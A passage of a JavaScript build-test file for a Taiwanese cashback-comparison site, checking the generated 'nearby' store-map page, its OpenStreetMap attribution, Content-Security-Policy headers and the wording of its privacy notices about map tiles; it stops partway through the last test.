// 店點資料、地圖設定與「我的羅盤」頁殼的建置測試：實際執行 build.mjs（輸出到 dist-test-geo-*，測完刪除）。
// 一律用 GEO_DIR 明確指定店點資料夾，不假設預設的 data/geo 有沒有快照、快照能不能用。
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { readFileSync, writeFileSync, appendFileSync, existsSync, mkdtempSync, mkdirSync, cpSync, rmSync, readdirSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { makeGeoOsm } from './make-geo-osm.mjs';
import { serialize } from '../scripts/geo-match.mjs';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
// 不讓外面的環境變數影響這裡的建置
const baseEnv = Object.fromEntries(Object.entries(process.env).filter(([k]) => !/^(SITE_URL|REPO_URL|OUT_DIR|DATA_DIR|LINK_STYLE|SPA|CI|GITHUB_ACTIONS|VERCEL.*|CF_PAGES.*|GEO_DIR|MAP_CONFIG|GAME_CONFIG|GEO_STRICT|CONTACT_URL|SITE_OPERATOR|HOSTING_NAME|PROMO_CONFIG|PROMO_STATE|PROMOS_STRICT|PROMOS_PREVIEW|PROMOS_OFF)$/.test(k)));
const made = [];
after(() => { for (const p of made) rmSync(p, { recursive: true, force: true }); });

const FIXTURE = 'tests/fixtures/geo';
let seq = 0;
function build(env = {}) {
  const name = `dist-test-geo-${process.pid}-${seq++}`;
  made.push(join(root, name));
  const r = spawnSync(process.execPath, ['build.mjs'], { cwd: root, env: { ...baseEnv, OUT_DIR: name, ...env }, encoding: 'utf8' });
  return { name, dir: join(root, name), status: r.status, out: r.stdout + r.stderr };
}
const run = (script, args = [], env = {}) => {
  const r = spawnSync(process.execPath, [script, ...args], { cwd: root, env: { ...baseEnv, ...env }, encoding: 'utf8' });
  return { status: r.status, out: r.stdout + r.stderr };
};
const walk = (d) => readdirSync(d).flatMap((f) => { const p = join(d, f); return statSync(p).isDirectory() ? walk(p) : [p]; });
const read = (dir, rel) => readFileSync(join(dir, rel), 'utf8');
const json = (dir, rel) => JSON.parse(read(dir, rel));
const text = (html) => html.replace(/<[^>]+>/g, '');
const tmp = (prefix) => { const d = mkdtempSync(join(tmpdir(), prefix)); made.push(d); return d; };
/** 寫一份暫存的設定檔，回傳絕對路徑。 */
const configFile = (doc) => { const f = join(tmp('luopan-cfg-'), 'config.json'); writeFileSync(f, typeof doc === 'string' ? doc : JSON.stringify(doc)); return f; };
const mapConfig = () => JSON.parse(readFileSync(join(root, 'map.config.json'), 'utf8'));
/** 複製一份建置會讀的資料夾（放在系統暫存區，也就是專案之外）。 */
function dataCopy(mutate = () => {}) {
  const dir = tmp('luopan-geo-data-');
  mkdirSync(join(dir, 'site'));
  for (const f of ['channels', 'cards', 'accounts', 'payments', 'merchants', 'invest']) cpSync(join(root, 'data/site', `${f}.json`), join(dir, 'site', `${f}.json`));
  for (const f of ['channels.json', 'freshness.json', 'source-state.json']) if (existsSync(join(root, 'data', f))) cpSync(join(root, 'data', f), join(dir, f));
  const edit = (rel, fn) => { const p = join(dir, rel); const doc = JSON.parse(readFileSync(p, 'utf8')); const out = fn(doc); writeFileSync(p, JSON.stringify(out === undefined ? doc : out)); };
  mutate(edit, dir);
  return dir;
}
/** 取出某個 id 的區塊：到結束標記為止。 */
const block = (html, id, end) => { const at = html.indexOf(`id="${id}"`); assert.ok(at >= 0, `找不到 #${id}`); const rest = html.slice(at); const stop = rest.slice(1).search(end); return stop < 0 ? rest : rest.slice(0, stop + 1); };
const nearbyOf = (html) => block(html, 'nearby', /<\/section>/);
const sectionOf = (html, id) => block(html, id, /<h2[ >]/);

// 多項測試共用的三份建置：示範資料、真實資料的寫法（內容仍是示範店點）、沒有店點資料
const OSM_DIR = makeGeoOsm(join(root, `tests/.tmp/geo-osm-${process.pid}`));
made.push(OSM_DIR);
const fx = build({ GEO_DIR: FIXTURE });
const osm = build({ GEO_DIR: OSM_DIR });
const none = build({ GEO_DIR: join(tmpdir(), 'luopan-no-such-geo-dir') });
// 總開關關著（不輸出店家活動）的首頁：查詢器在最上面的舊順序
const fxOff = build({ GEO_DIR: FIXTURE, PROMOS_OFF: '1' });
const noneOff = build({ GEO_DIR: join(tmpdir(), 'luopan-no-such-geo-dir'), PROMOS_OFF: '1' });
/** 這份建置有沒有輸出店家活動（站上的資料與總開關決定）。 */
const hasPromos = (home) => /<body[^>]* data-promos="1"/.test(home);
/** 這些字串依序出現在頁面上，每一個都要有。 */
const inOrder = (html, list) => { const pos = list.map((s) => html.indexOf(s)); assert.ok(pos.every((p, i) => p > 0 && (i === 0 || p > pos[i - 1])), list.map((s, i) => `${s} ${pos[i]}`).join('、')); };

test('示範資料：建置成功、通過 check-dist；「附近」頁有互動區與示範標示；格子檔和索引一致；純線上通路略過並印警告', () => {
  assert.equal(fx.status, 0, fx.out);
  const chk = run('scripts/check-dist.mjs', [fx.name]);
  assert.equal(chk.status, 0, chk.out);
  const home = read(fx.dir, 'index.html');
  const nearby = nearbyOf(read(fx.dir, 'nearby/index.html'));
  assert.match(nearby, /<p class="stale" id="n-fixture">這是示範用的虛構店點/);
  assert.match(nearby, /<span class="n-fixture-tag">示範資料<\/span>/);
  assert.ok(text(nearby).includes('示範用的虛構店點，不是 OpenStreetMap 資料。'));
  assert.ok(!text(nearby).includes('© OpenStreetMap 貢獻者，依'), '示範資料不掛 OpenStreetMap 的店點出處');
  assert.match(home, /<body [^>]*data-geo="1"[^>]* data-game="ask">/);
  assert.match(home, hasPromos(home) ? /<section class="hero has-nearby" id="find">/ : /<section class="hero has-nearby">/);
  assert.match(read(fxOff.dir, 'index.html'), /<section class="hero has-nearby">\s*<h1>消費前先查：刷哪張、怎麼付比較划算<\/h1>/);

  const idx = json(fx.dir, 'data/geo/index.json');
  assert.equal(idx.v, 1);
  assert.equal(idx.cellE5, 10000);
  assert.equal(idx.fixture, true);
  assert.deepEqual([idx.license, idx.licenseUrl, idx.attribution, idx.source], ['none', null, '示範用的虛構店點', null]);
  const cells = readdirSync(join(fx.dir, 'data/geo/c')).sort();
  assert.deepEqual(cells, Object.keys(idx.cells).map((k) => `${k}.json`).sort());
  let total = 0;
  for (const k of Object.keys(idx.cells)) {
    const cell = json(fx.dir, `data/geo/c/${k}.json`);
    assert.equal(cell.v, 1);
    assert.equal(cell.p.length, idx.cells[k], k);
    total += cell.p.length;
  }
  assert.equal(total, idx.total);
  assert.deepEqual(idx.channels.map((c) => c.id), [...idx.channels.map((c) => c.id)].sort(), '通路依 id 升冪');
  assert.ok(idx.cells['1215_250'] >= 15 && idx.cells['1214_250'] === 1, '台北車站那一格與西邊隔壁格');
  // 人工新增的點（來源 x1）：格子檔那一列多第五欄 1；其他列沒有
  const main = json(fx.dir, 'data/geo/c/1215_250.json').p;
  const t101 = idx.channels.findIndex((c) => c.id === 'taipei101');
  const manual = main.filter((r) => r[2] === t101);
  assert.equal(manual.length, 1);
  assert.deepEqual(manual[0].slice(3), ['購物中心', 1]);
  assert.ok(main.filter((r) => r[2] !== t101).every((r) => r.length === 4));
  // 簡稱與補充說明來自品牌對照表
  assert.equal(idx.channels.find((c) => c.id === 'seven-eleven').abbr, '7-11');
  assert.ok(idx.channels.find((c) => c.id === 'cpc').note.includes('直營'));
  // 純線上通路：政策性過濾，整個通路略過、印警告、建置照常
  assert.ok(!idx.channels.some((c) => c.id === 'momo'));
  assert.match(fx.out, /店點資料：.*momo.*純線上通路.*略過/);
  for (const f of ['leaflet.js', 'leaflet.css', 'LICENSE', 'images/marker-icon.png']) assert.ok(existsSync(join(fx.dir, 'assets/vendor/leaflet', f)), f);
  assert.ok(read(fx.dir, 'assets/vendor/leaflet/leaflet.js').startsWith('/* @preserve\n * Leaflet 1.9.4'), '保留著作權聲明');
  const areas = json(fx.dir, 'data/geo/areas.json');
  assert.ok(areas.v === 1 && areas.areas.some((a) => a.id === 'taipei-main-station'));
  assert.match(nearby, /data-areas-checked="1"/);
  assert.match(nearby, /data-cell-km="10"/);
  assert.match(nearby, new RegExp(`data-geo-ver="[0-9a-f]{10}"`));
  assert.match(nearby, /data-leaflet="assets\/vendor\/leaflet\/" data-leaflet-ver="1\.9\.4"/);
});

test('「附近」頁的 DOM 與首頁的入口：順序、必要的 id、沒有 JavaScript 時的替代清單只列有店點的通路', () => {
  const home = read(fx.dir, 'index.html');
  const page = read(fx.dir, 'nearby/index.html');
  const nearby = nearbyOf(page);
  // 標題是這一頁唯一的 h1；總開關關著時不提店家活動
  assert.equal(page.match(/<h1[ >]/g).length, 1);
  assert.ok(page.includes(`<h1 id="n-h">${hasPromos(page) ? '附近的店家活動與刷卡回饋' : '附近的實體通路'}</h1>\n<section class="nearby js-only" id="nearby" aria-labelledby="n-h"`));
  const offPage = read(fxOff.dir, 'nearby/index.html');
  assert.ok(offPage.includes('<h1 id="n-h">附近的實體通路</h1>') && !offPage.includes('店家活動') && !offPage.includes('n-only'));
  // 「只看有活動的」只在有店家活動的建置輸出，在清單上方，先藏著等資料到（不印 0 家）
  assert.equal(/<p class="n-only" id="n-only-row" hidden><label><input type="checkbox" id="n-only" autocomplete="off"> <span id="n-only-t"><\/span><\/label><\/p>\s*<p class="muted small" id="n-only-note" hidden><\/p>\s*<ol id="n-list"/.test(nearby), hasPromos(page));
  assert.match(page, /<a href="[^"]*" aria-current="page">附近<\/a>/);
  assert.match(page, /<link rel="canonical" href="[^"]*\/nearby\/">/);
  assert.ok(read(fx.dir, 'sitemap.xml').includes('/nearby/</loc>'));
  // 還沒查之前的說明要和標題一致：開著時提到店家活動；不把話說滿（本站只收錄部分品牌）
  const intro = (h) => text((h.match(/<p id="n-summary"[^>]*>([\s\S]*?)<\/p>/) || [])[1] || '');
  assert.equal(intro(page).includes('有收錄的店家活動，以及刷哪張卡'), hasPromos(page));
  assert.ok(intro(offPage).includes('這裡會列出那一帶的實體通路，以及在那裡刷哪張卡、用哪個支付的回饋率。'));
  for (const h of [home, page]) assert.ok(!/有沒有(店家)?活動/.test(h));
  assert.ok(!page.includes('id="finder"') && !page.includes('id="results"'), '這一頁沒有查詢器');
  // 首頁只有入口：id 留著（舊連結 /#nearby 不死），一句話加一顆連到「附近」頁的按鈕，沒有任何互動區的元件
  const entry = nearbyOf(home);
  assert.match(home, /<section class="nearby-entry" id="nearby" aria-label="附近">\s*<p>[^<]+<\/p>\s*<a class="btn" href="\.\/nearby\/">[^<]+<\/a>\s*<\/section>/);
  assert.ok(!/data-geo-ver|\sid="n-/.test(home) && !entry.includes('<button'), '首頁沒有地圖、清單與定位鈕');
  const order = ['id="n-locate"', 'id="n-demo"', 'id="n-privacy"', 'id="n-privacy-more"', 'id="n-status"', 'id="n-msg"', 'id="n-tiles-ask"', 'id="n-map-note"', 'id="n-map"', 'id="n-map-desc"', 'id="n-search-here"',
    'id="n-fixture"', 'id="n-area"', 'id="n-radius"', 'id="n-last"', 'id="n-tiles"', 'id="n-tiles-note"', 'id="n-finder"', 'id="n-basis"', 'id="n-amount"', 'id="n-owned"', 'id="n-new"', 'id="n-nocond"', 'id="n-list-h"', 'id="n-summary"', 'id="n-attr"', 'id="n-list"', 'id="n-more"', 'id="n-tail"'];
  let at = -1;
  for (const id of order) { const i = nearby.indexOf(id); assert.ok(i > at, `${id} 不存在或順序不對`); at = i; }
  // 常駐短說明：位置那一段與底圖那一段各有 id（給兩顆按鈕的 aria-describedby 用），「了解詳情」緊接在後面、同一區塊、預設收合
  assert.match(nearby, /<p class="muted small" id="n-privacy"><span id="n-privacy-loc">座標只在瀏覽器裡用；[^<]*約 10 公里方格。<\/span><span id="n-privacy-tiles">開底圖時 OpenStreetMap 會收到你的 IP；[^<]*<\/span><\/p>\s*<details class="more" id="n-privacy-more"><summary>了解詳情<\/summary>/);
  // 估算設定：預設金額寫在畫面上，旁邊有回首頁查詢器的連結
  assert.ok(text(nearby).includes('以 NT$1,000 估算（預設金額）') && /id="n-amount"[^>]* value="1000"/.test(nearby));
  assert.match(block(nearby, 'n-finder', /<\/details>/), /<a href="\.\.\/(?:index\.html)?#finder">首頁的查詢器<\/a>/);
  assert.match(nearby, /<option value="500">500 公尺<\/option><option value="1000" selected>1 公里<\/option><option value="2000">2 公里<\/option><option value="5000">5 公里<\/option>/);
  assert.match(nearby, /<a href="https:\/\/osmfoundation\.org\/wiki\/Privacy_Policy" target="_blank" rel="noopener">OpenStreetMap 基金會及其內容傳遞服務商的隱私政策 ↗<\/a>/);
  assert.ok(text(nearby).includes('回饋是看通路、不是看分店'));
  // 開關關著的首頁：查詢器 → 附近 → 無 JS 替代清單 → 任務條 → 常用通路；原本 h1 下面的說明搬到「這個站怎麼幫你省」
  const offHome = read(fxOff.dir, 'index.html');
  assert.ok(!hasPromos(offHome));
  inOrder(offHome, ['id="finder"', 'id="results"', 'id="nearby"', 'id="g-strip"', '<h2>常用通路</h2>', '<h2>這個站怎麼幫你省</h2>', '<p class="lead">']);
  assert.equal(offHome.match(/<p class="lead">/g).length, 1);
  // 有店家活動的首頁：活動打頭，查詢器、附近、常用通路依序往下，說明收進收合列，任務條在最底
  if (hasPromos(home)) inOrder(home, ['<h1>今天有哪些店家活動</h1>', 'id="p-today"', 'id="home-promos"', 'id="home-promos-all"', '<h2>查一家店：活動與刷哪張卡</h2>', 'id="finder"', 'id="results"', 'id="nearby"', '<h2>常用通路</h2>', '<h2>快到期的優惠</h2>', '<summary>刷卡回饋怎麼算、怎麼排</summary>', '<p class="lead">', 'id="g-strip"']);
  assert.equal(home.match(/<p class="lead">/g).length, 1);
  assert.match(home, /<p class="g-strip js-only" id="g-strip" hidden><\/p>/);
  assert.ok(!home.includes('id="nearby-nojs"'), '通路清單跟著搬到「附近」頁');
  const nojs = block(page, 'nearby-nojs', /<\/section>/);
  assert.match(nojs, /<section class="no-js-only" id="nearby-nojs">|id="nearby-nojs">/);
  assert.ok(text(nojs).includes('附近店點與地圖需要 JavaScript。'));
  const links = [...nojs.matchAll(/href="\.\.\/channels\/([a-z0-9-]+)\/"/g)].map((m) => m[1]).sort();
  assert.deepEqual(links, json(fx.dir, 'data/geo/index.json').channels.map((c) => c.id).sort());
  assert.ok(!links.includes('momo') && !links.includes('linepay'));
  // 精簡查詢器
  assert.match(home, /<form class="finder compact" id="finder"/);
  assert.match(home, /<div class="field" id="f-channel-field">/);
  assert.match(home, /<fieldset class="opts" id="f-opts">/);
  assert.match(home, /<button type="button" class="btn-ghost f-more js-only" id="f-more" aria-expanded="false" aria-controls="f-channel-field f-opts">更多選項<\/button>/);
  const channel = read(fx.dir, 'channels/pxmart/index.html');
  assert.match(channel, /<form class="finder" id="finder" data-channel="pxmart"/);
  assert.ok(!channel.includes('id="f-more"') && !channel.includes('id="f-opts"'));
  assert.match(channel, /<section id="results" data-ch="pxmart" data-cat="cat-supermarket">/);
  assert.match(read(fx.dir, 'channels/cat-dining/index.html'), /<section id="results" data-ch="cat-dining" data-cat="cat-dining">/);
});

test('真實資料的寫法：索引帶授權資訊；「附近」頁有 OpenStreetMap 與 ODbL 的出處連結，緊接在摘要下面；頁尾與關於頁也有', () => {
  assert.equal(osm.status, 0, osm.out);
  assert.equal(run('scripts/check-dist.mjs', [osm.name]).status, 0);
  const idx = json(osm.dir, 'data/geo/index.json');
  assert.deepEqual([idx.fixture, idx.license, idx.licenseUrl, idx.attribution, idx.source],
    [false, 'ODbL-1.0', 'https://opendatacommons.org/licenses/odbl/1-0/', '© OpenStreetMap contributors', 'https://www.openstreetmap.org/copyright']);
  const home = read(osm.dir, 'nearby/index.html');
  const nearby = nearbyOf(home);
  assert.match(nearby, /<p id="n-summary" class="muted">[^<]*<\/p>\s*<p class="muted small" id="n-attr">店點資料 <a href="https:\/\/www\.openstreetmap\.org\/copyright" target="_blank" rel="noopener">© OpenStreetMap 貢獻者<\/a>，依<a href="https:\/\/opendatacommons\.org\/licenses\/odbl\/1-0\/" target="_blank" rel="noopener">開放資料庫授權（ODbL）<\/a>提供，資料時間 [^<]*2026[^<]*。<\/p>/);
  assert.ok(!nearby.includes('n-fixture') && !nearby.includes('示範資料') && !nearby.includes('虛構'));
  assert.match(nearby, /data-fixture=""/);
  const footer = home.slice(home.indexOf('<footer'));
  assert.match(footer, /<a href="https:\/\/www\.openstreetmap\.org\/copyright" target="_blank" rel="noopener">地圖與店點資料 © OpenStreetMap 貢獻者 ↗<\/a>/);
  assert.ok(read(osm.dir, 'index.html').includes('地圖與店點資料 © OpenStreetMap 貢獻者'));
  for (const f of ['index.html', 'nearby/index.html']) assert.ok(!read(fx.dir, f).includes('地圖與店點資料 © OpenStreetMap 貢獻者'), '示範資料的頁尾沒有這一項');
  const about = read(osm.dir, 'about/index.html');
  const method = sectionOf(about, 'method');
  assert.ok(method.includes('data/geo/index.json') && method.includes('ODbL') && method.includes('Leaflet（BSD 二條款授權）') && method.includes('本站人工標註'));
  assert.match(text(method), /設計為每週重新整理一次，這一版的資料時間是 [^。]*2026/);
  const fxMethod = sectionOf(read(fx.dir, 'about/index.html'), 'method');
  assert.ok(fxMethod.includes('這個版本用的是示範用的虛構店點，不是真實門市。地圖程式使用 Leaflet') && !fxMethod.includes('data/geo/index.json'));
});

test('GEO_DIR 指向不存在的資料夾：沒有「附近」頁與入口、不輸出店點與地圖程式，其餘照常', () => {
  assert.equal(none.status, 0, none.out);
  assert.equal(run('scripts/check-dist.mjs', [none.name]).status, 0);
  const home = read(none.dir, 'index.html');
  assert.ok(!home.includes('id="nearby"') && !home.includes('id="nearby-nojs"') && !home.includes('has-nearby'));
  assert.ok(!existsSync(join(none.dir, 'nearby')) && !home.includes('nearby/') && !read(none.dir, 'sitemap.xml').includes('/nearby/'));
  assert.ok(!existsSync(join(none.dir, 'data/geo')) && !existsSync(join(none.dir, 'assets/vendor')));
  assert.ok(!/<body [^>]*data-geo=/.test(home));
  assert.match(home, /<body [^>]* data-game="ask">/);
  // 首頁和原本幾乎相同：說明留在 h1 下面，只多了任務條、主選單的「我的羅盤」與「更多選項」
  const offHome = read(noneOff.dir, 'index.html');
  assert.match(offHome, /<h1>消費前先查：刷哪張、怎麼付比較划算<\/h1>\s*<p class="lead">/);
  assert.ok(offHome.includes('id="g-strip"') && offHome.includes('id="f-more"') && offHome.includes('id="me-link"'));
  assert.equal(run('scripts/check-dist.mjs', [noneOff.name]).status, 0);
  if (hasPromos(home)) inOrder(home, ['<h1>今天有哪些店家活動</h1>', 'id="home-promos"', 'id="finder"', '<h2>常用通路</h2>', '<p class="lead">', 'id="g-strip"']);
  assert.ok(home.includes('id="g-strip"') && home.includes('id="f-more"') && home.includes('id="me-link"'));
  assert.match(none.out, /沒有輸出地圖：沒有店點快照/);
  for (const f of ['nearby.js', 'nearby-map.js', 'game.js', 'game-ui.js', 'geo.js']) assert.ok(existsSync(join(none.dir, 'assets', f)), f);
});

test('資料夾在專案之外也能建置：DATA_DIR 在系統暫存區而不設 GEO_DIR；GEO_DIR 明確指到專案之外', () => {
  const data = dataCopy();
  const a = build({ DATA_DIR: data });
  assert.equal(a.status, 0, a.out);
  assert.ok(!read(a.dir, 'index.html').includes('id="nearby"'));
  const geoOut = join(tmp('luopan-geo-out-'), 'geo');
  cpSync(join(root, FIXTURE), geoOut, { recursive: true });
  const b = build({ DATA_DIR: data, GEO_DIR: geoOut });
  assert.equal(b.status, 0, b.out);
  assert.ok(read(b.dir, 'index.html').includes('id="nearby"'));
  assert.equal(json(b.dir, 'data/geo/index.json').total, json(fx.dir, 'data/geo/index.json').total);
  // 品牌對照表與地名表都找不到時：簡稱取通路名稱的前兩個字、地名表是空清單、示範按鈕不輸出
  const bare = join(tmp('luopan-geo-bare-'), 'geo');
  mkdirSync(bare);
  cpSync(join(root, FIXTURE, 'places.json'), join(bare, 'places.json'));
  const c = build({ DATA_DIR: data, GEO_DIR: bare });
  assert.equal(c.status, 0, c.out);
  assert.equal(json(c.dir, 'data/geo/index.json').channels.find((x) => x.id === 'familymart').abbr, '全家');
  assert.deepEqual(json(c.dir, 'data/geo/areas.json').areas, []);
  const nearby = nearbyOf(read(c.dir, 'nearby/index.html'));
  assert.ok(!nearby.includes('id="n-demo"') && nearby.includes('id="n-locate"'));
  assert.match(nearby, /data-areas-checked=""/);
});

test('內容安全政策：img-src 只為設定檔的圖磚網域放寬；tiles 為 null 時不放寬，也沒有底圖的勾選框與詢問', () => {
  const want = "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data: https://tile.openstreetmap.org; connect-src 'self'; base-uri 'self'; form-action 'none'; object-src 'none'";
  const cspOf = (dir) => (read(dir, 'index.html').match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)"/) || [])[1].replace(/&#39;/g, "'");
  // 只看設定檔，不看有沒有店點資料
  assert.equal(cspOf(fx.dir), want);
  assert.equal(cspOf(none.dir), want);
  const vercel = JSON.parse(readFileSync(join(root, 'vercel.json'), 'utf8'));
  const headers = Object.fromEntries(vercel.headers[0].headers.map((h) => [h.key, h.value]));
  assert.equal(headers['Content-Security-Policy'], `${want}; frame-ancestors 'none'`);
  assert.equal(headers['Permissions-Policy'], 'camera=(), microphone=(), geolocation=(self)');

  const t = build({ GEO_DIR: FIXTURE, MAP_CONFIG: configFile({ ...mapConfig(), tiles: null }) });
  assert.equal(t.status, 0, t.out);
  assert.equal(cspOf(t.dir), want.replace(' https://tile.openstreetmap.org', ''));
  const nearby = nearbyOf(read(t.dir, 'nearby/index.html'));
  assert.ok(!nearby.includes('id="n-tiles"') && !nearby.includes('id="n-tiles-ask"') && !nearby.includes('id="n-tiles-note"'));
  assert.ok(!text(nearby).includes('街道底圖來自 OpenStreetMap') && !text(nearby).includes('會收到你的 IP') && !nearby.includes('osmfoundation.org'));
  assert.match(nearby, /data-tiles="" data-tile-attr="" data-tile-attr-url="" data-tile-cors="" data-tile-max=""/);
  assert.ok(nearby.includes('id="n-map"') && nearby.includes('id="n-area"'));
  const about = read(t.dir, 'about/index.html');
  assert.ok(!about.includes('街道底圖（圖磚）由') && !about.includes('頁地圖的街道底圖來自'));
  // 設定檔和 vercel.json 對不上時 check-dist 要擋
  const chk = run('scripts/check-dist.mjs', [t.name], { MAP_CONFIG: configFile({ ...mapConfig(), tiles: null }) });
  assert.equal(chk.status, 1);
  assert.match(chk.out, /vercel\.json：Content-Security-Policy 缺少與頁面一致的/);
  const mismatch = run('scripts/check-dist.mjs', [t.name]);
  assert.equal(mismatch.status, 1);
  assert.match(mismatch.out, /img-src 必須正好是/);
});

test('底圖什麼時候會問：常駐短說明照實寫「定位才先問、其他方式直接載入、勾選過之後定位也直接載入」，而且和按鈕關聯；詳細說明與關於頁一致', () => {
  for (const t of [fx, osm]) {
    const nearby = nearbyOf(read(t.dir, 'nearby/index.html'));
    const tiles = text((nearby.match(/<span id="n-privacy-tiles">([\s\S]*?)<\/span>/) || [])[1] || '');
    assert.equal(tiles, '開底圖時 OpenStreetMap 會收到你的 IP；還沒選過時，定位後先問你，示範、選地區直接載入。');
    // 原本常駐的兩段完整說法一個字都不少，收在同一區塊的「了解詳情」裡
    const whole = text(block(nearby, 'n-privacy-more', /<\/details>/));
    assert.ok(whole.includes('街道底圖來自 OpenStreetMap：還沒選過時，定位後載入前會先問你；選地區、示範或點地圖時會直接載入。不想連過去，先取消勾選「載入街道底圖」。'));
    assert.ok(whole.includes('按下後瀏覽器會先問你要不要提供位置。本站的程式只在你的瀏覽器裡用座標算距離，不會把座標傳到任何伺服器；為了下載附近的店點檔，本站主機看得出你在哪一個約 10 公里見方的方格。'));
    // 規格 4.8 的行為：選地區、示範、點泡泡在還沒選過底圖時是直接載入。短說明不可以只寫「載入前會先問你」
    assert.ok(!text(nearby).includes('街道底圖來自 OpenStreetMap，載入前會先問你。'), '不可以對所有情況都承諾「載入前會先問你」');
    assert.ok(tiles.includes('先問你') && tiles.includes('直接載入') && whole.includes('取消勾選「載入街道底圖」'));
    // 按鈕在 DOM 裡排在說明前面：用 aria-describedby 讓螢幕閱讀器在按之前就讀到
    assert.match(nearby, /<button type="button" class="btn" id="n-locate" aria-describedby="n-privacy-loc">用我的位置找附近<\/button>/);
    assert.match(nearby, /<button type="button" class="btn-ghost" id="n-demo" aria-describedby="n-privacy-tiles">先用台北車站示範<\/button>/);
    const loc = text((nearby.match(/<span id="n-privacy-loc">([\s\S]*?)<\/span>/) || [])[1] || '');
    assert.equal(loc, '座標只在瀏覽器裡用；主機看得出你在哪個約 10 公里方格。');
    for (const id of ['n-privacy-loc', 'n-privacy-tiles']) assert.equal(nearby.split(`id="${id}"`).length - 1, 1, `${id} 只出現一次`);
    // 詳細說明與關於頁講的是同一件事
    const more = text(block(nearby, 'n-privacy-more', /<\/details>/));
    assert.ok(more.includes('還沒選過要不要載入底圖時，這次瀏覽用過定位找附近的話會先問你') && more.includes('會直接載入，這時地圖範圍和你的位置無關'));
    const privacy = text(sectionOf(read(t.dir, 'about/index.html'), 'privacy'));
    assert.ok(privacy.includes('還沒選過要不要載入底圖時，這次瀏覽用過定位找附近的話會先問你；'));
    assert.ok(privacy.includes('沒用過定位時（選地區、示範、點地圖上的數字或搜尋這個區域）會直接載入。'));
    assert.ok(!privacy.includes('才可能載入；用定位找附近時會先問你。'));
    // 查核發現（PH-1）：「定位時第一次會先問你」不可以寫成沒有條件的句子。只要親手勾過「載入街道底圖」（設定存成 on），
    // 之後第一次定位就不會再問、以使用者位置為中心的圖磚請求直接送出。常駐短說明的「會先問你」要帶條件（還沒選過時）；
    // 勾選框旁的說明、詳細說明與關於頁要寫出「勾選過之後定位也直接載入，範圍以你的位置為中心」
    const note = text((nearby.match(/<p[^>]* id="n-tiles-note">([\s\S]*?)<\/p>/) || [])[1] || '');
    assert.equal(note, '勾選時，OpenStreetMap 的伺服器會收到你的 IP 位址，以及你正在看的地圖範圍。勾選之後，用定位找附近也會直接載入，範圍以你的位置為中心。');
    assert.ok(tiles.includes('還沒選過時，定位後先問你') && !tiles.includes('第一次載入前會先問你'), '常駐短說明的「會先問你」要帶條件');
    for (const [where, t2] of [['詳細說明', more], ['關於頁', privacy]]) {
      assert.ok(t2.includes('勾選過「載入街道底圖」') && t2.includes('用定位找附近也會直接載入，範圍以你的位置為中心'), `${where}要寫出勾選過之後定位也直接載入`);
      assert.ok(!t2.includes('這次瀏覽用過定位找附近的話，第一次會先問你'), `${where}不可以留著沒有條件的「第一次會先問你」`);
    }
  }
  // 沒有設定圖磚：沒有底圖那一段，示範鈕也就沒有要關聯的說明；定位鈕的關聯照舊
  const t = build({ GEO_DIR: FIXTURE, MAP_CONFIG: configFile({ ...mapConfig(), tiles: null }) });
  assert.equal(t.status, 0, t.out);
  const nearby = nearbyOf(read(t.dir, 'nearby/index.html'));
  assert.ok(!nearby.includes('n-privacy-tiles') && !text(nearby).includes('街道底圖'));
  assert.match(nearby, /<button type="button" class="btn-ghost" id="n-demo">先用台北車站示範<\/button>/);
  assert.match(nearby, /id="n-locate" aria-describedby="n-privacy-loc"/);
  assert.match(nearby, /<span id="n-privacy-loc">[^<]*方格。<\/span><\/p>\s*<details class="more" id="n-privacy-more"><summary>了解詳情<\/summary>/);
});

test('換圖磚供應者：告訴使用者「資料交給誰」的句子跟著設定檔的 tiles.name，不留 OpenStreetMap；check-dist 擋寫死的名字', () => {
  const other = { ...mapConfig(), tiles: { ...mapConfig().tiles, name: '範例圖磚', url: 'https://tiles.example.com/{z}/{x}/{y}.png', attribution: '© 範例圖磚公司', attributionUrl: 'https://tiles.example.com/copyright', privacyUrl: 'https://tiles.example.com/privacy', provider: '範例圖磚公司（美國）' } };
  const cfg = configFile(other);
  // 預設的設定：名稱就是 OpenStreetMap，五個地方都有它
  const base = nearbyOf(read(fx.dir, 'nearby/index.html'));
  assert.match(base, /data-tile-max="19" data-tile-name="OpenStreetMap"/);
  for (const s of ['開底圖時 OpenStreetMap 會收到你的 IP', '街道底圖來自 OpenStreetMap：', '會連到 OpenStreetMap，對方會收到你的 IP 位址', '載入街道底圖（OpenStreetMap）', '勾選時，OpenStreetMap 的伺服器會收到你的 IP 位址']) assert.ok(text(base).includes(s), s);
  // 示範資料（店點出處本來就不掛 OpenStreetMap）換供應者：整個附近區塊與關於頁的底圖說明都不該再出現 OpenStreetMap
  const t = build({ GEO_DIR: FIXTURE, MAP_CONFIG: cfg });
  assert.equal(t.status, 0, t.out);
  const home = read(t.dir, 'nearby/index.html');
  const nearby = nearbyOf(home);
  assert.match(home, /img-src &#39;self&#39; data: https:\/\/tiles\.example\.com;/);
  assert.match(nearby, /data-tiles="https:\/\/tiles\.example\.com\/\{z\}\/\{x\}\/\{y\}\.png"/);
  assert.match(nearby, /data-tile-name="範例圖磚"/);
  for (const s of ['開底圖時 範例圖磚 會收到你的 IP', '街道底圖來自 範例圖磚：', '會連到 範例圖磚，對方會收到你的 IP 位址', '載入街道底圖（範例圖磚）', '勾選時，範例圖磚 的伺服器會收到你的 IP 位址', '街道底圖由 範例圖磚公司（美國） 提供']) assert.ok(text(nearby).includes(s), s);
  // 剩下的「OpenStreetMap」只能是在講店點資料不是它的（示範資料的聲明），不能是在講底圖交給誰
  const rest = text(nearby).replace(/示範用的虛構店點，不是 OpenStreetMap 資料。|這是示範用的虛構店點，不是真實門市，也不是 OpenStreetMap 資料，只用來預覽功能。/g, '');
  assert.ok(!rest.includes('OpenStreetMap'), rest.slice(Math.max(0, rest.indexOf('OpenStreetMap') - 40), rest.indexOf('OpenStreetMap') + 40));
  const about = read(t.dir, 'about/index.html');
  assert.ok(text(sectionOf(about, 'disclaimer')).includes('「附近」頁地圖的街道底圖來自 範例圖磚，是使用者開啟後才載入的外部內容。'));
  assert.ok(!text(sectionOf(about, 'disclaimer')).includes('OpenStreetMap'));
